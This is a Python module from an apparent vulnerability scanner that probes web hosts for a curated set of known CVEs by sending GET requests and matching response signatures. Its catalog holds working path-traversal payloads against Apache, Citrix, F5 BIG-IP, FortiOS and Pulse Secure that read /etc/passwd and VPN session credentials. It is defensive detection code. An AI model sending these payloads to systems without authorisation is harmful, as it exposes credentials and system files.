# ============================================================
# modules/cve_probe_scanner.py — Known-CVE detection probes
# Maps to: OWASP WSTG-CONF / WSTG-INPV, CWE-22 et al.
# ============================================================
#
# Curated, read-only detection for high-profile CVEs (CISA KEV regulars).
# Every probe is a benign GET confirming a vulnerability *indicator* via a
# response signature. Active RCE / code-eval variants are NOT implemented.
#
# A check may carry optional request headers[] (e.g. MS15-034's crafted Range) —
# they ride on the GET and never add a request body, so the probe stays read-only.
# curl --path-as-is required so ../ and ..; sequences are not normalised away.
# Probes run concurrently per host for speed.
# ============================================================

from __future__ import annotations

import asyncio
import json
import logging
import re
from pathlib import Path

from core.config import ScanConfig
from core.models import Vulnerability
from core.tool_runner import run_tool

log = logging.getLogger("redscanner")

# Extra CVE checks are loaded from here at runtime so the catalog can grow
# without code changes. Same schema as the built-in _CVE_CHECKS entries.
_EXTERNAL_CATALOG = Path(__file__).resolve().parent.parent / "assets" / "cve_probes.json"

_CVE_CHECKS: list[dict] = [
    {
        "cve": "CVE-2021-41773",
        "cwe": "CWE-22",
        "name": "Apache HTTP Server 2.4.49/2.4.50 path traversal",
        "severity": "high",
        "cvss": 7.5,
        "paths": [
            "/icons/.%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd",
            "/cgi-bin/.%2e/.%2e/.%2e/.%2e/etc/passwd",
        ],
        "match": r"root:.*:0:0:",
        "remediation": "Upgrade Apache httpd to 2.4.51+. If mod_cgi is enabled this traversal is also RCE.",
    },
    {
        "cve": "CVE-2019-19781",
        "cwe": "CWE-22",
        "name": "Citrix ADC / Gateway directory traversal",
        "severity": "critical",
        "cvss": 9.8,
        "paths": ["/vpn/../vpns/cfg/smb.conf"],
        "match": r"\[global\]",
        "require_status": 200,
        "remediation": "Apply Citrix's CTX267027 fix / upgrade the ADC/Gateway build. Traversal here is a known RCE chain.",
    },
    {
        "cve": "CVE-2020-5902",
        "cwe": "CWE-22",
        "name": "F5 BIG-IP TMUI authenticated-bypass file read",
        "severity": "critical",
        "cvss": 9.8,
        "paths": [
            "/tmui/login.jsp/..;/tmui/locallb/workspace/fileRead.jsp?fileName=/etc/passwd",
            "/tmui/login.jsp/..;/tmui/locallb/workspace/fileRead.jsp?fileName=/etc/f5-release",
        ],
        "match": r"root:.*:0:0:|BIG-IP release [\d.]+",
        "remediation": "Upgrade BIG-IP to a fixed version and restrict TMUI to the management network. The ..; bypass also enables RCE.",
    },
    {
        "cve": "CVE-2018-13379",
        "cwe": "CWE-22",
        "name": "Fortinet FortiOS SSL-VPN credentials disclosure",
        "severity": "critical",
        "cvss": 9.8,
        "paths": ["/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession"],
        "match": r"var fgt_lang\s*=",
        "remediation": "Upgrade FortiOS and rotate all VPN credentials — this file leaks active session usernames/passwords.",
    },
    {
        "cve": "CVE-2019-11510",
        "cwe": "CWE-22",
        "name": "Pulse Secure VPN arbitrary file read",
        "severity": "critical",
        "cvss": 10.0,
        "paths": [
            "/dana-na/../dana/html5acc/guacamole/../../../../../../../etc/passwd?/dana/html5acc/guacamole/",
        ],
        "match": r"root:.*:0:0:",
        "remediation": "Upgrade Pulse Secure / Ivanti to a fixed build and rotate any credentials that may have been exposed.",
    },
    {
        "cve": "CVE-2017-9841",
        "cwe": "CWE-94",
        "name": "PHPUnit eval-stdin.php exposed (manual RCE confirmation)",
        "severity": "medium",
        "cvss": 5.3,
        "paths": [
            "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
            "/vendor/phpunit/src/Util/PHP/eval-stdin.php",
        ],
        "match": None,
        "require_status": 200,
        "exposure_only": True,
        "remediation": "Remove phpunit from the web root / production dependencies; it must never be web-reachable.",
    },
    {
        "cve": "",
        "cwe": "CWE-200",
        "name": "Spring Boot Actuator /env (or similar) exposed unauthenticated",
        "severity": "high",
        "cvss": 7.5,
        "paths": ["/actuator/env", "/env", "/actuator/heapdump"],
        "match": r"(\"propertySources\"|spring\.|JAVA_HOME|HEAPDUMP)",
        "require_status": 200,
        "vuln_type": "actuator_env_exposed",
        "remediation": "Disable or authenticate Actuator endpoints in production; never expose /env or /heapdump publicly.",
    },
]

_CONCURRENCY = 8


class CVEProbeScanner:
    """Read-only detection probes for a curated set of known CVEs."""

    def __init__(self, config: ScanConfig):
        self.config = config
        # Built-in checks plus any validated entries from assets/cve_probes.json.
        self.checks = all_checks()

    async def run(self, targets: list[str]) -> list[Vulnerability]:
        seen: set[str] = set()
        bases: list[str] = []
        for target in targets:
            base = target if target.startswith("http") else f"http://{target}"
            base = base.rstrip("/")
            if base in seen:
                continue
            seen.add(base)
            bases.append(base)

        vulns: list[Vulnerability] = []
        for base in bases:
            vulns.extend(await self._probe_host(base))
        log.info("CVE probe scanner reported %s findings", len(vulns))
        return vulns

    async def _probe_host(self, base: str) -> list[Vulnerability]:
        sem = asyncio.Semaphore(_CONCURRENCY)

        async def _one(check: dict) -> Vulnerability | None:
            async with sem:
                return await self._run_check(base, check)

        results = await asyncio.gather(*[_one(c) for c in self.checks], return_exceptions=True)
        vulns: list[Vulnerability] = []
        for r in results:
            if isinstance(r, Exception) or r is None:
                continue
            vulns.append(r)
        return vulns

    async def _run_check(self, base: str, check: dict) -> Vulnerability | None:
        pattern = re.compile(check["match"]) if check.get("match") else None
        # match_all: every pattern in the list must be present (e.g. CVE-2020-3452
        # requires two distinct file-content markers to confirm the LFI).
        all_patterns = [re.compile(p) for p in check.get("match_all", [])]
        # Optional extra request headers (e.g. MS15-034 needs a crafted Range).
        # A benign GET with a header is still read-only — no body is ever sent.
        headers = [h for h in check.get("headers", []) if isinstance(h, str)]
        for path in check["paths"]:
            status, body = await self._fetch(f"{base}{path}", headers)
            if status is None:
                continue

            req_status = check.get("require_status")
            if req_status is not None and status != req_status:
                continue

            if check.get("exposure_only"):
                # Endpoint-reachability signal: the configured status (default 200)
                # on a page that isn't an obvious soft-404 / catch-all.
                want = req_status if req_status is not None else 200
                if status == want and not _looks_like_catchall(body):
                    return self._finding(base, path, check, status,
                                         f"GET {path} → HTTP {status} (endpoint reachable)")
                continue

            if all_patterns and all(p.search(body) for p in all_patterns):
                snippet = _first_match_snippet(all_patterns[0], body)
                return self._finding(base, path, check, status,
                                     f"GET {path} → HTTP {status}; matched '{snippet}' (+{len(all_patterns) - 1} more)")

            if pattern is not None and pattern.search(body):
                snippet = _first_match_snippet(pattern, body)
                return self._finding(base, path, check, status,
                                     f"GET {path} → HTTP {status}; matched '{snippet}'")
        return None

    def _finding(self, base: str, path: str, check: dict, status: int, evidence: str) -> Vulnerability:
        exposure = check.get("exposure_only", False)
        cve = check.get("cve") or ""
        label = f"{check.get('name') or cve or 'known CVE'}" + (f" ({cve})" if cve else "")
        desc = (
            f"{label}. "
            + ("The vulnerable endpoint is reachable; confirm exploitability manually with "
               "the target's authorization before reporting as RCE."
               if exposure else
               "An unauthenticated request returned the expected vulnerable-system signature, "
               "confirming the target is affected.")
        )
        refs = [r for r in check.get("references", []) if isinstance(r, str)]
        if refs:
            desc += " References: " + ", ".join(refs) + "."
        if check.get("vuln_type"):
            vtype = check["vuln_type"]
        elif cve:
            vtype = f"cve_probe_{cve.lower().replace('-', '_')}"
        else:
            vtype = "cve_probe_indicator"
        cve_id = cve if re.match(r"^CVE-\d{4}-\d+$", cve) else None
        return Vulnerability(
            vuln_type=vtype,
            severity=check["severity"],
            url=f"{base}{path}",
            parameter=None,
            payload=path,
            description=desc,
            remediation=check.get("remediation", ""),
            evidence=evidence,
            tool="cve_probe_scanner",
            cve_id=cve_id,
            cwe_id=check.get("cwe", ""),
            cvss_score=check["cvss"],
        )

    async def _fetch(self, url: str, headers: list[str] | None = None) -> tuple[int | None, str]:
        t = min(self.config.timeout, 12)
        cmd = ["curl", "-s", "-i", "--path-as-is", "-A", "Mozilla/5.0",
               "--max-time", str(t)]
        for h in headers or []:
            cmd += ["-H", h]
        cmd.append(url)
        result = await run_tool(
            cmd,
            timeout=t + 5,
            quiet=True,
        )
        out = result.get("stdout") or ""
        if not out:
            return None, ""
        head, _, body = out.partition("\r\n\r\n")
        if not body and "\n\n" in out:
            head, _, body = out.partition("\n\n")
        status: int | None = None
        for line in head.splitlines():
            s = line.strip()
            if s.upper().startswith("HTTP/"):
                parts = s.split()
                if len(parts) >= 2 and parts[1].isdigit():
                    status = int(parts[1])
        return status, body


def _looks_like_catchall(body: str) -> bool:
    low = body.lower()
    return any(m in low for m in ("not found", "404", "<!doctype html", "page not found")) and len(body) > 200


def _first_match_snippet(pattern: re.Pattern, body: str, width: int = 60) -> str:
    m = pattern.search(body)
    if not m:
        return ""
    text = m.group(0)
    return (text[:width] + "…") if len(text) > width else text


def _load_external_checks() -> list[dict]:
    """Load + validate extra CVE checks from assets/cve_probes.json.

    Missing file is fine (returns []). A malformed file or a bad entry is logged
    and skipped rather than crashing the scan — the built-in checks always run.
    """
    if not _EXTERNAL_CATALOG.is_file():
        return []
    try:
        raw = json.loads(_EXTERNAL_CATALOG.read_text(encoding="utf-8"))
    except (json.JSONDecodeError, OSError) as e:
        log.warning("cve_probe: could not read %s (%s) — using built-in checks only", _EXTERNAL_CATALOG.name, e)
        return []

    entries = raw.get("checks", raw) if isinstance(raw, dict) else raw
    if not isinstance(entries, list):
        log.warning("cve_probe: %s has no 'checks' list — ignoring", _EXTERNAL_CATALOG.name)
        return []

    valid: list[dict] = []
    for i, entry in enumerate(entries):
        ok, why = _validate_check(entry)
        if ok:
            valid.append(entry)
        else:
            log.warning("cve_probe: skipping external check #%s (%s)", i, why)
    if valid:
        log.info("cve_probe: loaded %s external check(s) from %s", len(valid), _EXTERNAL_CATALOG.name)
    return valid


def _validate_check(entry: object) -> tuple[bool, str]:
    """A check needs paths + severity + cvss + (a matcher or exposure_only), and
    every regex it carries must compile."""
    if not isinstance(entry, dict):
        return False, "not an object"
    paths = entry.get("paths")
    if not isinstance(paths, list) or not all(isinstance(p, str) for p in paths) or not paths:
        return False, "missing/invalid 'paths'"
    if entry.get("severity") not in {"critical", "high", "medium", "low", "info"}:
        return False, "missing/invalid 'severity'"
    if not isinstance(entry.get("cvss"), (int, float)):
        return False, "missing/invalid 'cvss'"
    if not (entry.get("match") or entry.get("match_all") or entry.get("exposure_only")):
        return False, "no matcher (need match, match_all or exposure_only)"
    headers = entry.get("headers", [])
    if not isinstance(headers, list) or not all(isinstance(h, str) and ":" in h for h in headers):
        return False, "invalid 'headers' (want a list of 'Name: value' strings)"
    refs = entry.get("references", [])
    if not isinstance(refs, list) or not all(isinstance(r, str) for r in refs):
        return False, "invalid 'references' (want a list of strings)"
    try:
        if entry.get("match"):
            re.compile(entry["match"])
        for p in entry.get("match_all", []):
            re.compile(p)
    except re.error as e:
        return False, f"bad regex ({e})"
    # Normalise required fields the finding builder reads.
    entry.setdefault("cwe", "")
    entry.setdefault("remediation", "")
    entry.setdefault("name", entry.get("cve", "known CVE"))
    return True, ""


def all_checks() -> list[dict]:
    """The active catalog: built-in checks plus validated external ones. Used by
    `main.py --list-cves` and by the scanner itself. Order is built-in first."""
    return list(_CVE_CHECKS) + _load_external_checks()


def catalog_report() -> dict:
    """Lint the CVE catalog without scanning: how many checks load, and why any
    external entry was skipped. Powers `main.py --validate-catalog` and is cheap
    enough to drop into CI. Returns a dict so callers can format / exit on it."""
    builtin = len(_CVE_CHECKS)
    skipped: list[tuple[int, str]] = []
    loaded_external = 0
    if _EXTERNAL_CATALOG.is_file():
        try:
            raw = json.loads(_EXTERNAL_CATALOG.read_text(encoding="utf-8"))
            entries = raw.get("checks", raw) if isinstance(raw, dict) else raw
            if isinstance(entries, list):
                for i, entry in enumerate(entries):
                    ok, why = _validate_check(entry)
                    if ok:
                        loaded_external += 1
                    else:
                        if isinstance(entry, dict):
                            paths = entry.get("paths")
                            first_path = paths[0] if isinstance(paths, list) and paths else None
                            name = entry.get("cve") or entry.get("name") or first_path or "(unnamed entry)"
                        else:
                            name = "(not an object)"
                        skipped.append((i, f"{name}: {why}"))
            else:
                skipped.append((-1, "external catalog has no 'checks' list"))
        except (json.JSONDecodeError, OSError) as e:
            skipped.append((-1, f"unreadable external catalog: {e}"))
    return {
        "catalog_path": str(_EXTERNAL_CATALOG),
        "builtin": builtin,
        "external_loaded": loaded_external,
        "total": builtin + loaded_external,
        "skipped": skipped,
    }
